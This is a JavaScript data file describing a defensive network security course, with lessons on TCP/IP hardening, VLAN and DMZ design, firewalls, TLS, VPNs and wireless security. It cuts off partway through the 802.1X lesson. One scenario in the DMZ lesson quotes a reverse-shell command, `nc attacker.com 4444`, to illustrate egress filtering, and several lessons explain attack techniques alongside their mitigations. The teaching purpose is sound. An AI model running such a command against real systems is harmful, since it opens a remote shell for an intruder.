export const course2 = {
  title: 'Network Security',
  category: 'Network & Infrastructure',
  level: 'Intermediate',
  duration: '7 hours',
  thumbnail: 'network-nodes',
  status: 'Published',
  description: 'Explore secure network architecture, TCP/IP protocol security, next-generation firewalls, VLAN segmentation, TLS/IPsec/WireGuard VPNs, wireless enterprise security (WPA3-Enterprise), and IDS/IPS packet analysis.',
  objectives: [
    'Analyze protocol vulnerabilities across the OSI and TCP/IP stacks including ARP, DNS, TCP, and BGP.',
    'Design segmented enterprise networks with VLANs, DMZs, ACLs, and Next-Generation Firewalls.',
    'Configure and evaluate encrypted tunnels using TLS 1.3, IPsec, and WireGuard.',
    'Secure enterprise wireless networks with WPA3, IEEE 802.1X, RADIUS, and EAP-TLS.',
    'Write and tune IDS/IPS detection rules (Suricata/Snort) and analyze network traffic flows.',
    'Defend against volumetric, protocol, and application-layer Distributed Denial of Service (DDoS) attacks.'
  ],
  resources: [
    'NIST SP 800-41 Rev. 1: Guidelines on Firewalls and Firewall Policy',
    'NIST SP 800-77 Rev. 1: Guide to IPsec VPNs',
    'RFC 8446: The Transport Layer Security (TLS) Protocol Version 1.3',
    'Suricata Open Source IDS/IPS Documentation (docs.suricata.io)'
  ],
  assignments: [
    {
      title: 'Design a Segmented Enterprise Network Architecture & Firewall Rulebase',
      problem: 'A medium-sized financial technology company currently operates a flat `/16` corporate network where employee laptops, public web servers, PostgreSQL databases, and IoT building sensors share the same broadcast domain.',
      objectives: [
        'Partition the flat network into isolated security zones (Public DMZ, User VLAN, Database Tier, Management VLAN, IoT Quarantine VLAN).',
        'Create a default-deny stateful firewall rule table specifying source, destination, protocol, port, and action.',
        'Specify Layer 2 and DNS security controls (Dynamic ARP Inspection, DHCP Snooping, DNSSEC).'
      ],
      instructions: [
        'Define IPv4 subnets and VLAN IDs for at least five distinct security zones.',
        'Write an explicit ordered firewall rule table (minimum 8 rules) ending with an implicit/explicit Deny All rule.',
        'Explain how traffic flows from an external customer browser to the web server and from the web server to the internal database without exposing the database to the internet.',
        'Describe how administrative SSH/RDP access is restricted via a hardened Bastion Host / Jump Box.'
      ],
      deliverables: 'A zone subnet architecture table, an ordered stateful firewall policy table, and a technical explanation of Layer 2/Layer 3 containment controls.'
    }
  ],
  modules: [
    {
      number: 1,
      title: 'OSI & TCP/IP Protocol Security',
      lessons: [
        {
          title: 'OSI Layer Vulnerabilities & TCP/IP Stack Hardening',
          duration: '15 min',
          videoTitle: 'OSI Model Explained | OSI Animation | Open System Interconnection Model | OSI 7 layers | TechTerms',
          videoChannel: 'TechTerms',
          videoUrl: 'https://www.youtube.com/watch?v=vv4y_uOneC0',
          intro: 'Core internet protocols (Ethernet, IP, ICMP, TCP, UDP) were originally engineered for connectivity and resilience rather than cryptographic security. Understanding how each layer encapsulates data reveals why security controls must operate across the entire stack.',
          objectives: [
            'Map security threats and defensive protocols to each layer of the OSI and TCP/IP models.',
            'Analyze the TCP 3-way handshake and explain how SYN cookies mitigate SYN flood exhaustion.',
            'Apply host and router stack hardening parameters.'
          ],
          concepts: 'Each protocol layer introduces distinct trust assumptions. At Layer 2, MAC addresses and ARP replies are unauthenticated by default. At Layer 3, source IP addresses can be spoofed unless routers enforce BCP 38 ingress/egress filtering. At Layer 4, stateful TCP connection tables can be exhausted by half-open SYN floods unless SYN cookies and rate limits are active.',
          terminology: [
            ['Encapsulation', 'Wrapping upper-layer protocol data units (PDUs) with lower-layer headers and trailers for transmission.'],
            ['TCP SYN Cookies', 'Stateless technique encoding connection state into the Initial Sequence Number (ISN) to resist SYN flood exhaustion.'],
            ['BCP 38 (Ingress Filtering)', 'Network filtering standard that drops packets with spoofed source IP addresses outside the customer allocated prefix.'],
            ['MTU / Fragmentation', 'Maximum Transmission Unit — splitting oversized IP packets, historically abused for firewall evasion.']
          ],
          stepsTitle: 'Inspecting & Hardening TCP/IP Stack Parameters',
          steps: [
            'Verify TCP SYN cookies are enabled (`net.ipv4.tcp_syncookies = 1` on Linux).',
            'Disable acceptance of ICMP redirects (`net.ipv4.conf.all.accept_redirects = 0`) to prevent routing table manipulation.',
            'Enable Reverse Path Forwarding (`net.ipv4.conf.all.rp_filter = 1`) to drop spoofed source packets.',
            'Restrict exposed UDP services or enforce response rate limiting to prevent reflection amplification.'
          ],
          exampleTitle: 'Practical Lab Activity: Observing the TCP 3-Way Handshake',
          example: 'In Wireshark or `tcpdump`, capture a local HTTP/HTTPS connection. Trace the three handshake packets: `[SYN]` (client seq=0), `[SYN, ACK]` (server seq=0, ack=1), and `[ACK]` (client seq=1, ack=1), and inspect the TCP Window Size and Options fields.',
          scenarioTitle: 'Real-World Scenario: Spoofed UDP Reflection Amplification',
          scenario: 'Attackers send small UDP queries with a forged source IP (the victim address) to misconfigured open memcached or DNS resolvers. Servers that implement BCP 38 source address validation prevent spoofed packets from ever leaving the origin network.',
          takeaways: [
            'Foundational TCP/IP headers lack built-in authentication unless paired with IPsec or TLS.',
            'TCP SYN cookies protect server backlog queues during volumetric connection floods.',
            'Source address validation (BCP 38) and reverse path filtering defeat IP spoofing.'
          ],
          references: [
            'RFC 4987: TCP SYN Flooding Attacks and Common Mitigations',
            'IETF BCP 38 (RFC 2827): Network Ingress Filtering'
          ]
        },
        {
          title: 'Securing Layer 2 & Naming: ARP, DHCP & DNSSEC',
          duration: '20 min',
          videoTitle: 'ARP and DNS Poisoning - CompTIA Network+ N10-009 - 4.2',
          videoChannel: "Professor Messer's IT Lab / Practical Networking",
          videoUrl: 'https://www.youtube.com/watch?v=2QijB5GtNE4',
          intro: 'Before a host can send an IP packet or load a web page, it relies on DHCP for IP assignment, ARP for local MAC resolution, and DNS for domain name translation. Securing these foundational services prevents adversary-in-the-middle interception.',
          objectives: [
            'Explain how gratuitous ARP and rogue DHCP servers enable local traffic interception.',
            'Configure switch port security, DHCP Snooping, and Dynamic ARP Inspection (DAI).',
            'Understand how DNSSEC, DNS-over-HTTPS (DoH), and DNS-over-TLS (DoT) protect name resolution.'
          ],
          concepts: 'Address Resolution Protocol (ARP) is stateless: hosts cache whichever MAC-to-IP mapping they receive last. Enterprise managed switches counter this with DHCP Snooping (which builds a trusted binding table of MAC, IP, VLAN, and switch port) and Dynamic ARP Inspection (DAI), which drops any ARP packet that contradicts the binding table. For DNS, DNSSEC adds cryptographic digital signatures (RRSIG, DNSKEY, DS records) to verify authenticity of DNS records.',
          terminology: [
            ['DHCP Snooping', 'Layer 2 switch feature that blocks unauthorized DHCP server responses on untrusted access ports.'],
            ['Dynamic ARP Inspection (DAI)', 'Switch security feature that validates ARP packets against the trusted DHCP Snooping binding database.'],
            ['DNSSEC', 'Domain Name System Security Extensions — digitally signs DNS records to prevent cache poisoning.'],
            ['DoT / DoH', 'DNS over TLS (port 853) and DNS over HTTPS (port 443) — encrypt DNS queries between stub resolvers and recursive resolvers.']
          ],
          stepsTitle: 'Enabling Layer 2 Access Switch Protections',
          steps: [
            'Enable DHCP Snooping on the user VLAN and mark only uplink trunks to legitimate DHCP servers as `trusted`.',
            'Enable Dynamic ARP Inspection (DAI) on the VLAN to validate ARP replies against the DHCP Snooping binding table.',
            'Configure Port Security to limit the maximum number of MAC addresses per access port.',
            'Disable unused switch ports and assign them to an unrouted blackhole VLAN.'
          ],
          exampleTitle: 'Practical Lab Activity: Querying DNSSEC Records with dig',
          example: 'Run `dig +dnssec cloudflare.com A` or `Resolve-DnsName cloudflare.com -DnssecOk` in PowerShell. Inspect the `RRSIG` (Resource Record Signature) returned alongside the `A` record and verify the `ad` (Authenticated Data) flag in the response header.',
          scenarioTitle: 'Real-World Scenario: BGP & DNS Hijacking of Financial Services',
          scenario: 'When attackers poison an unvalidated DNS cache, users typing the correct domain URL are silently directed to a malicious IP. Combining DNSSEC validation with strict HSTS (HTTP Strict Transport Security) prevents both resolution tampering and TLS downgrade.',
          takeaways: [
            'DHCP Snooping and Dynamic ARP Inspection work together to stop Layer 2 spoofing on local networks.',
            'DNSSEC provides cryptographic integrity and origin authentication for DNS records; DoH/DoT provide query confidentiality.',
            'Unused physical switch ports should always be administratively shut down.'
          ],
          references: [
            'NIST SP 800-81-2: Secure Domain Name System (DNS) Deployment Guide',
            'RFC 4033: DNS Security Introduction and Requirements'
          ]
        }
      ]
    },
    {
      number: 2,
      title: 'Network Segmentation, VLANs & DMZ Design',
      lessons: [
        {
          title: 'VLAN Segmentation, Subnets & East-West Traffic Control',
          duration: '15 min',
          videoTitle: 'VLAN Explained',
          videoChannel: 'PowerCert Animated Videos',
          videoUrl: 'https://www.youtube.com/watch?v=jC6MJTh9fRE',
          intro: 'Flat networks allow a single compromised workstation or printer to communicate directly with every server in the building. Network segmentation restricts lateral (East-West) movement by isolating workloads into distinct broadcast and routing domains.',
          objectives: [
            'Design IEEE 802.1Q VLANs and IP subnets aligned with functional security zones.',
            'Prevent VLAN hopping by hardening trunk ports and changing the default Native VLAN.',
            'Enforce inter-VLAN Access Control Lists (ACLs) and internal firewall policies.'
          ],
          concepts: 'IEEE 802.1Q inserts a 4-byte VLAN tag into Ethernet frames so a single physical switch fabric can host isolated logical networks (e.g., VLAN 10 Employee Workstations, VLAN 20 Servers, VLAN 30 Guest Wi-Fi, VLAN 40 IoT/Printers). Traffic between VLANs must traverse a Layer 3 router or firewall where stateful policies inspect and filter East-West connections.',
          terminology: [
            ['IEEE 802.1Q', 'Networking standard that supports Virtual LANs (VLANs) on an Ethernet network via frame tagging.'],
            ['East-West Traffic', 'Network traffic moving laterally between servers or workstations inside a data center or LAN.'],
            ['North-South Traffic', 'Network traffic entering or leaving the organization perimeter to/from external networks.'],
            ['Private VLAN (PVLAN)', 'Switch feature that isolates ports within the same VLAN so endpoints can only talk to the default gateway, not each other.']
          ],
          stepsTitle: 'Hardening 802.1Q VLAN Segmentation',
          steps: [
            'Group assets by sensitivity and trust level into separate VLANs and IPv4/IPv6 subnets.',
            'Disable Dynamic Trunking Protocol (DTP) and explicitly set user ports to `switchport mode access`.',
            'Change the Native VLAN on trunk links from VLAN 1 to an unused, dedicated VLAN ID.',
            'Route all inter-VLAN traffic through a stateful firewall enforcing default-deny zone policies.'
          ],
          exampleTitle: 'Practical Example: Isolating Campus IoT & Lab Machines',
          example: 'Place campus smart HVAC sensors and printers on VLAN 40 with an ACL permitting outbound connections only to the print server on TCP port 9100/631 and blocking all initiation of connections toward VLAN 10 (Faculty) and VLAN 20 (Student Databases).',
          scenarioTitle: 'Real-World Scenario: Casino Fish Tank Thermometer Intrusion',
          scenario: 'In a famous incident, attackers compromised an internet-connected aquarium sensor located on the same flat network as corporate servers, pivoting laterally to exfiltrate data. Isolating IoT devices on a restricted VLAN with zero access to internal subnets completely prevents this pivot.',
          takeaways: [
            'Segmentation contains the blast radius of a compromise by restricting East-West lateral movement.',
            'VLANs separate Layer 2 broadcast domains, but inter-VLAN routing must be filtered by stateful ACLs/firewalls.',
            'Guest Wi-Fi and IoT devices must never share a subnet with corporate workstations or servers.'
          ],
          references: [
            'NSA Network Infrastructure Security Guidance',
            'IEEE 802.1Q Virtual Bridged Local Area Networks Standard'
          ]
        },
        {
          title: 'DMZ Architecture, Bastion Hosts & Reverse Proxies',
          duration: '15 min',
          videoTitle: 'What is a DMZ? (Demilitarized Zone)',
          videoChannel: 'PowerCert Animated Videos',
          videoUrl: 'https://www.youtube.com/watch?v=dqlzQXo1wqo',
          intro: 'Public-facing services such as web servers, mail gateways, and API endpoints must be reachable from the internet—making them prime targets. A Demilitarized Zone (DMZ) and multi-tier architecture ensure that even if a public web front-end is compromised, internal databases remain protected.',
          objectives: [
            'Compare single-firewall (three-legged) and dual-firewall DMZ topologies.',
            'Deploy reverse proxies and Web Application Firewalls (WAFs) in the public tier.',
            'Secure administrative access using hardened Bastion Hosts (Jump Boxes).'
          ],
          concepts: 'In a three-tier architecture (Web/Proxy Tier -> Application Tier -> Database Tier), external users connect only to the Reverse Proxy in the DMZ over HTTPS (TCP 443). The DMZ proxy forwards validated requests to the internal Application Tier, which in turn queries the Database Tier. Direct connections from the internet to the Application or Database tiers are strictly dropped.',
          terminology: [
            ['DMZ (Screened Subnet)', 'A perimeter network zone positioned between the untrusted internet and the trusted internal network.'],
            ['Reverse Proxy', 'A gateway server that accepts client requests on behalf of backend servers, providing TLS termination, load balancing, and origin hiding.'],
            ['Bastion Host / Jump Box', 'A heavily hardened, monitored gateway server used as the sole entry point for administrative SSH/RDP access.'],
            ['Split-Horizon DNS', 'Serving public DNS records for external users while keeping internal hostnames on private DNS servers.']
          ],
          stepsTitle: 'Designing a Three-Tier Screened Subnet Architecture',
          steps: [
            'Place the Reverse Proxy / WAF in the DMZ subnet; allow inbound TCP 443 from `0.0.0.0/0` only to the proxy.',
            'Place application servers in an internal App Zone; allow TCP 8080/8443 only from the DMZ Reverse Proxy IP.',
            'Place database servers in a restricted Data Zone; allow TCP 5432/3306 only from the App Zone servers.',
            'Block outbound internet initiation from the Data Zone to prevent direct data exfiltration or reverse shells.'
          ],
          exampleTitle: 'Practical Lab Activity: Tracing Multi-Tier Firewall Rules',
          example: 'Verify that a packet with `Src: 203.0.113.5` (Internet) and `Dst: 10.20.30.15:5432` (Database Zone) is dropped at the perimeter firewall, whereas `Src: 10.10.20.10` (App Server) to `Dst: 10.20.30.15:5432` is permitted.',
          scenarioTitle: 'Real-World Scenario: Blocking Reverse Shell Exfiltration from a Web Server',
          scenario: 'An attacker discovers a remote code execution flaw on a DMZ web server and attempts to initiate an outbound connection (`nc attacker.com 4444`) to download tools. Because egress filtering on the DMZ blocks all outbound connections initiated by the web server, the payload fails to connect.',
          takeaways: [
            'Never place database servers in a public DMZ or assign them public IP addresses.',
            'Egress (outbound) firewall filtering is just as important as ingress (inbound) filtering.',
            'Bastion hosts centralize administrative access logging, MFA enforcement, and session recording.'
          ],
          references: [
            'NIST SP 800-41 Rev. 1: Guidelines on Firewalls and Firewall Policy',
            'OWASP Reverse Proxy & Deployment Architecture Guidelines'
          ]
        }
      ]
    },
    {
      number: 3,
      title: 'Firewalls, NAT & Stateful Inspection',
      lessons: [
        {
          title: 'Packet Filtering, Stateful Inspection & Next-Gen Firewalls (NGFW)',
          duration: '15 min',
          videoTitle: 'What is a Firewall?',
          videoChannel: 'PowerCert Animated Videos',
          videoUrl: 'https://www.youtube.com/watch?v=kDEX1HXybrU',
          intro: 'Firewalls have evolved from simple Layer 3/4 header filters into stateful inspection engines and Layer 7 Next-Generation Firewalls (NGFWs) capable of deep packet inspection and application awareness.',
          objectives: [
            'Contrast stateless packet filters with stateful inspection connection tracking (`conntrack`).',
            'Explain how Next-Generation Firewalls (NGFWs) identify applications regardless of port numbers.',
            'Write deterministic, conflict-free firewall rule sets.'
          ],
          concepts: 'Stateless ACLs evaluate each packet in isolation using the 5-tuple (Source IP, Destination IP, Source Port, Destination Port, Protocol). Stateful firewalls maintain a dynamic state table tracking active TCP handshakes and UDP pseudo-sessions, automatically permitting legitimate return traffic that matches an established outbound session while dropping unsolicited inbound ACK/FIN packets. NGFWs add Layer 7 application identification, user identity integration, and inline IPS.',
          terminology: [
            ['5-Tuple', 'The five values uniquely identifying a network flow: Src IP, Dst IP, Src Port, Dst Port, and L4 Protocol.'],
            ['Stateful Inspection', 'Tracking the state of active network connections (`NEW`, `ESTABLISHED`, `RELATED`, `INVALID`) to make filtering decisions.'],
            ['Default Deny (Implicit Deny)', 'Security posture where all traffic not explicitly permitted by a rule is automatically dropped.'],
            ['Shadowed Rule', 'A firewall rule that is never reached because a broader rule above it matches the same traffic first.']
          ],
          stepsTitle: 'Ordering & Auditing a Stateful Firewall Policy',
          steps: [
            'Place explicit high-priority block rules (e.g., drop `INVALID` state packets and bogon/spoofed IPs) at the top.',
            'Order specific `ALLOW` rules from most granular (host-to-host) to broader subnet rules.',
            'Allow `ESTABLISHED, RELATED` return traffic for authorized sessions.',
            'End the policy with an explicit `LOG and DROP ALL` rule and audit regularly for shadowed or unused rules.'
          ],
          exampleTitle: 'Practical Lab Activity: Writing a Linux nftables / UFW Host Policy',
          example: 'Review a minimal host firewall policy: default incoming policy `DROP`, default outgoing policy `ACCEPT`, allow incoming loopback (`lo`), allow `ct state established,related`, and allow incoming TCP port `443` and `22` (rate-limited) from management subnets.',
          scenarioTitle: 'Real-World Scenario: Detecting Non-Standard Port Evasion',
          scenario: 'Malware attempts to bypass a traditional port-based firewall by tunneling command-and-control traffic over TCP port 443 using a custom binary protocol instead of valid TLS. An NGFW inspects the application layer handshake, detects non-TLS traffic on port 443, and blocks the flow.',
          takeaways: [
            'Firewall rules are evaluated top-down on a first-match basis; rule ordering is critical.',
            'Stateful inspection prevents attackers from sneaking unsolicited TCP ACK packets past the perimeter.',
            'Every production firewall policy must end with Default Deny and log blocked connection attempts.'
          ],
          references: [
            'NIST SP 800-41 Rev. 1: Guidelines on Firewalls and Firewall Policy',
            'Netfilter / nftables Documentation'
          ]
        },
        {
          title: 'Web Application Firewalls (WAF) & DDoS Mitigation',
          duration: '15 min',
          videoTitle: 'What is a Web Application Firewall (WAF)?',
          videoChannel: 'F5 DevCentral Community',
          videoUrl: 'https://www.youtube.com/watch?v=p8CQcF_9280',
          intro: 'Network firewalls must allow TCP port 443 traffic so users can visit a website—which means HTTP-layer attacks pass right through Layer 4 firewalls. Web Application Firewalls (WAFs) and DDoS scrubbing centers defend availability and HTTP application integrity.',
          objectives: [
            'Distinguish between Volumetric (L3/L4), Protocol (L4), and Application-Layer (L7) DDoS attacks.',
            'Configure WAF rulesets (OWASP Core Rule Set) to detect SQLi, XSS, and scanner traffic.',
            'Deploy Anycast CDN caching, rate limiting, and bot mitigation to protect origin servers.'
          ],
          concepts: 'DDoS attacks fall into three categories: Volumetric floods (UDP amplification saturating bandwidth in Gbps), Protocol state exhaustion (SYN floods, fragmented packet floods exhausting firewall/load-balancer state tables), and Layer 7 HTTP floods (thousands of bots requesting expensive database search endpoints). A WAF inspects HTTP headers, URI parameters, and request bodies against signature and anomaly scores (such as the OWASP ModSecurity Core Rule Set).',
          terminology: [
            ['Anycast Routing', 'Advertising the same IP prefix from multiple global PoPs so traffic is absorbed by the nearest scrubbing center.'],
            ['OWASP CRS', 'OWASP Core Rule Set — open-source detection rules for Web Application Firewalls protecting against Top 10 attacks.'],
            ['Rate Limiting', 'Restricting the number of requests a client IP, token, or session can make within a sliding time window.'],
            ['Origin Cloaking', 'Configuring the backend web server to accept traffic only from the WAF/CDN IP ranges so attackers cannot bypass the WAF.']
          ],
          stepsTitle: 'Deploying Defense Against Layer 7 HTTP Floods',
          steps: [
            'Place an Anycast CDN and WAF in front of public web endpoints and lock down origin firewall rules to CDN IPs only.',
            'Cache static assets at the edge and enforce strict per-IP and per-endpoint rate limits on login and search APIs.',
            'Enable OWASP Core Rule Set in anomaly-scoring mode, tuning false positives before switching from Detect to Block.',
            'Configure connection timeouts to mitigate slow-rate attacks (e.g., Slowloris).'
          ],
          exampleTitle: 'Practical Lab Activity: Examining Express Rate Limit Headers',
          example: 'Inspect the `RateLimit-Policy`, `RateLimit-Limit`, `RateLimit-Remaining`, and `RateLimit-Reset` HTTP response headers returned by AccessEase `authLimit` middleware in `server/index.js` (30 requests per 15-minute window).',
          scenarioTitle: 'Real-World Scenario: Bypassing a WAF via Direct-to-Origin IP Discovery',
          scenario: 'An organization places a cloud WAF in front of `portal.example.com`, but leaves the origin server public IP open to `0.0.0.0/0` and exposed in historical DNS records. Attackers send payloads directly to the origin IP, bypassing the WAF entirely until origin firewall allowlisting is enforced.',
          takeaways: [
            'A WAF is a strong defense-in-depth layer and virtual patching tool, but never a substitute for secure application code.',
            'Origin servers must reject direct connections that bypass the upstream WAF/reverse proxy.',
            'Endpoint-specific rate limiting protects expensive authentication and database operations.'
          ],
          references: [
            'OWASP ModSecurity Core Rule Set (coreruleset.org)',
            'CISA / NIST Guide to DDoS Mitigation'
          ]
        }
      ]
    },
    {
      number: 4,
      title: 'Secure Transport & VPNs (TLS 1.3, IPsec, WireGuard)',
      lessons: [
        {
          title: 'TLS 1.3 Architecture, Cipher Suites & HSTS',
          duration: '20 min',
          videoTitle: 'Transport Layer Security (TLS) - Computerphile',
          videoChannel: 'Computerphile',
          videoUrl: 'https://www.youtube.com/watch?v=0TLDTodL7Lc',
          intro: 'Transport Layer Security (TLS 1.3, RFC 8446) secures almost all web, API, and email traffic on the internet. Compared to legacy TLS 1.2, TLS 1.3 removes obsolete cryptographic primitives, mandates Forward Secrecy, and completes its handshake in a single round-trip (1-RTT).',
          objectives: [
            'Compare the 1-RTT TLS 1.3 handshake with the 2-RTT TLS 1.2 handshake.',
            'Explain why TLS 1.3 removed static RSA key exchange, CBC ciphers, RC4, 3DES, and SHA-1.',
            'Configure HTTP Strict Transport Security (HSTS) and mutual TLS (mTLS) for service-to-service authentication.'
          ],
          concepts: 'In TLS 1.3, the client sends its supported cipher suites and ECDHE key share in the very first `ClientHello` message. The server responds with `ServerHello`, its ECDHE key share, encrypted certificate, and `Finished` MAC—completing key agreement in 1-RTT and encrypting everything after `ServerHello`. All TLS 1.3 cipher suites use AEAD (such as `TLS_AES_256_GCM_SHA384` or `TLS_CHACHA20_POLY1305_SHA256`).',
          terminology: [
            ['1-RTT Handshake', 'TLS 1.3 handshake optimization completing cryptographic negotiation in a single network round-trip.'],
            ['HSTS', 'HTTP Strict Transport Security (`Strict-Transport-Security` header) instructing browsers to only connect via HTTPS.'],
            ['mTLS (Mutual TLS)', 'Two-way TLS authentication where both the server and the client present X.509 certificates.'],
            ['ALPN', 'Application-Layer Protocol Negotiation — TLS extension negotiating `h2` (HTTP/2) or `http/1.1` during the handshake.']
          ],
          stepsTitle: 'Hardening a Production Web Server TLS Configuration',
          steps: [
            'Disable SSLv2, SSLv3, TLS 1.0, and TLS 1.1; enable TLS 1.3 and TLS 1.2 (with ECDHE + AEAD cipher suites only).',
            'Configure automatic HTTP-to-HTTPS 301 redirects and send the `Strict-Transport-Security: max-age=63072000; includeSubDomains; preload` header.',
            'Enable OCSP Stapling so the server provides a signed, timestamped revocation proof during the handshake.',
            'Automate certificate renewal using ACME to prevent outage from expired certificates.'
          ],
          exampleTitle: 'Practical Lab Activity: Inspecting Negotiated TLS Protocol & Cipher',
          example: 'Run `curl -vI https://example.com` in a terminal and inspect the `SSL connection using TLSv1.3 / TLS_AES_256_GCM_SHA384` output line along with the `Strict-Transport-Security` response header.',
          scenarioTitle: 'Real-World Scenario: Preventing SSL Stripping on Public Wi-Fi',
          scenario: 'Without HSTS, a user typing `portal.university.edu` in their browser initially sends an unencrypted `http://` request on port 80, allowing a rogue hotspot to intercept the redirect. With HSTS preloading, the browser upgrades the connection to `https://` internally before sending a single packet.',
          takeaways: [
            'TLS 1.3 mandates Ephemeral Diffie-Hellman (Forward Secrecy) and AEAD ciphers on every connection.',
            'HSTS eliminates the initial plaintext HTTP request window vulnerable to SSL stripping.',
            'Mutual TLS (mTLS) provides strong cryptographic identity for microservice and API-to-API communication.'
          ],
          references: [
            'RFC 8446: The Transport Layer Security (TLS) Protocol Version 1.3',
            'Mozilla Server Side TLS Configuration Guidelines'
          ]
        },
        {
          title: 'VPN Technologies: IPsec, IKEv2 & WireGuard',
          duration: '15 min',
          videoTitle: 'What is IPsec VPN?',
          videoChannel: 'CBT Nuggets',
          videoUrl: 'https://www.youtube.com/watch?v=tlL_y7DGAvI',
          intro: 'Virtual Private Networks (VPNs) encapsulate and encrypt network traffic across untrusted public networks, connecting remote workers or branch offices securely.',
          objectives: [
            'Distinguish between IPsec Authentication Header (AH) and Encapsulating Security Payload (ESP) in Transport vs Tunnel modes.',
            'Trace the two phases of IKEv2 key negotiation.',
            'Understand WireGuard modern cryptographic design (Noise protocol framework, Curve25519, ChaCha20-Poly1305).'
          ],
          concepts: 'IPsec operates at Layer 3 using IKEv2 (UDP 500/4500) to authenticate peers and establish Security Associations (SAs), followed by ESP (IP Protocol 50) to encrypt and authenticate IP packets. In Tunnel Mode (used for site-to-site VPNs), the entire original IP packet is encapsulated inside a new outer IP header. WireGuard replaces complex cipher negotiation with a small (~4,000 lines of code) opinionated cryptographic suite and Cryptokey Routing.',
          terminology: [
            ['ESP', 'Encapsulating Security Payload — IPsec protocol providing confidentiality, data origin authentication, and anti-replay integrity.'],
            ['Tunnel vs Transport Mode', 'Tunnel mode encrypts the entire IP packet (header + payload); Transport mode encrypts only the IP payload.'],
            ['Cryptokey Routing', 'WireGuard design associating peer public keys directly with allowed tunnel IP addresses (`AllowedIPs`).'],
            ['Split Tunneling', 'Routing only corporate-destined subnets through the VPN while sending general internet traffic directly.' ]
          ],
          stepsTitle: 'Configuring a Secure Site-to-Site / Remote Access VPN Strategy',
          steps: [
            'Authenticate peers using strong X.509 certificates or pre-shared keys combined with user MFA.',
            'Enforce modern cryptographic suites (AES-256-GCM + ECDH Group 19/20 in IKEv2, or WireGuard).',
            'Restrict VPN client IP pools using internal firewall rules so VPN users can reach only authorized internal services.',
            'Keep VPN gateway appliances patched and prefer Zero Trust Network Access (ZTNA) per-application tunnels where possible.'
          ],
          exampleTitle: 'Practical Example: Reading a WireGuard Peer Configuration',
          example: 'Examine a WireGuard `[Interface]` and `[Peer]` configuration: the interface defines its private key and tunnel address (`10.8.0.2/24`), while the peer block binds the gateway `PublicKey` to `AllowedIPs = 10.20.0.0/16` and `PersistentKeepalive = 25`.',
          scenarioTitle: 'Real-World Scenario: Unpatched Perimeter VPN Appliance Exploitation',
          scenario: 'Historically, exposed SSL-VPN appliances with unpatched vulnerabilities or single-factor credentials have been a top initial access vector for ransomware. Combining WireGuard/IKEv2 with hardware MFA and internal network segmentation prevents a single VPN session from exposing the entire internal LAN.',
          takeaways: [
            'IPsec ESP in Tunnel Mode is the enterprise standard for site-to-site encryption across heterogeneous routers.',
            'WireGuard minimizes code complexity and eliminates cipher-downgrade attacks through fixed modern primitives.',
            'A VPN secures traffic in transit, but VPN clients must still be subject to least-privilege firewall rules inside the network.'
          ],
          references: [
            'NIST SP 800-77 Rev. 1: Guide to IPsec VPNs',
            'WireGuard Whitepaper by Jason A. Donenfeld (wireguard.com/papers/wireguard.pdf)'
          ]
        }
      ]
    },
    {
      number: 5,
      title: 'Wireless & Enterprise Access Security',
      lessons: [
        {
          title: 'Wireless Security Evolution: WPA2, WPA3 & SAE',
          duration: '15 min',
          videoTitle: 'Wireless Encryption - CompTIA A+ 220-1202 - 2.3',
          videoChannel: 'Professor Messer',
          videoUrl: 'https://www.youtube.com/watch?v=oQV7ZLu25KI',
          intro: 'Because radio frequency (RF) signals propagate through walls into parking lots and neighboring buildings, IEEE 802.11 wireless networks require robust link-layer encryption and mutual authentication.',
          objectives: [
            'Trace the vulnerabilities of legacy WEP, WPA-TKIP, and WPA2-PSK (4-way handshake offline dictionary attacks & KRACK).',
            'Explain how WPA3 Simultaneous Authentication of Equals (SAE / Dragonfly handshake) provides Forward Secrecy and resists offline cracking.',
            'Enable Protected Management Frames (IEEE 802.11w) to stop deauthentication spoofing.'
          ],
          concepts: 'In WPA2-Personal (PSK), an eavesdropper who captures a single 4-way EAPOL handshake can perform an offline GPU dictionary attack against the shared Wi-Fi passphrase. WPA3-Personal replaces the PSK handshake with Simultaneous Authentication of Equals (SAE), a zero-knowledge password-authenticated key exchange (PAKE) where every session derives a unique key with Forward Secrecy and forces attackers to interact live with the AP for every guess.',
          terminology: [
            ['SAE (Dragonfly)', 'Simultaneous Authentication of Equals — WPA3 handshake protocol resistant to offline dictionary attacks.'],
            ['IEEE 802.11w (PMF)', 'Protected Management Frames — authenticates deauthentication and disassociation frames to prevent Wi-Fi kicking attacks.'],
            ['Evil Twin AP', 'A rogue wireless access point broadcasting the same SSID as a legitimate network to lure clients.'],
            ['GCMP-256 / CCMP-128', 'Authenticated AES encryption modes used by WPA3 and WPA2 to protect wireless frames.']
          ],
          stepsTitle: 'Securing Wireless Access Points',
          steps: [
            'Configure WPA3-Enterprise (or WPA3-Personal for small offices) and disable legacy WEP, WPA, and WPS (Wi-Fi Protected Setup).',
            'Mandate Protected Management Frames (802.11w) to block forged deauthentication frames.',
            'Enable Client Isolation on guest and public SSIDs so connected wireless devices cannot send packets directly to each other.',
            'Monitor the RF environment with Wireless Intrusion Detection (WIDS) for unauthorized Evil Twin APs.'
          ],
          exampleTitle: 'Practical Example: Why WPS PIN Mode Was Broken',
          example: 'Wi-Fi Protected Setup (WPS) used an 8-digit PIN where the 8th digit was a checksum and the AP validated the first 4 digits and next 3 digits separately—reducing 100,000,000 combinations to just `10^4 + 10^3 = 11,000` guesses. Disabling WPS eliminates this flaw.',
          scenarioTitle: 'Real-World Scenario: Deauthentication & Handshake Capture Defense',
          scenario: 'On a legacy WPA2-PSK network without 802.11w, an attacker sends spoofed deauthentication frames to force a laptop to reconnect, captures the 4-way handshake, and cracks a weak passphrase offline. Upgrading to WPA3 with mandatory PMF blocks both the spoofed deauth and offline cracking.',
          takeaways: [
            'Shared passphrases (PSK) do not scale securely to enterprise environments because a single departing user compromises the key.',
            'WPA3 SAE prevents offline dictionary cracking of captured wireless handshakes.',
            'Protected Management Frames (802.11w) are mandatory in WPA3 and prevent deauthentication spoofing.'
          ],
          references: [
            'NIST SP 800-153: Guidelines for Securing Wireless Local Area Networks (WLANs)',
            'Wi-Fi Alliance WPA3 Specification'
          ]
        },
        {
          title: 'Enterprise 802.1X, RADIUS & EAP-TLS',
          duration: '15 min',
          videoTitle: 'How 802.1X works',
          videoChannel: 'CBT Nuggets',
          videoUrl: 'https://www.youtube.com/watch?v=SdC3ppnanAE',
          intro: 'In universities and enterprises, thousands of users connect via Wi-Fi and Ethernet ports. IEEE 802.1X Port-Based Network Access Control ensures that every individual user or device authenticates with unique credentials or certificates before the switch port or AP opens access.',
          objectives: [
            'Identify the three roles in IEEE 802.1X: Supplicant, Authenticator, and Authentication Server (RADIUS).',
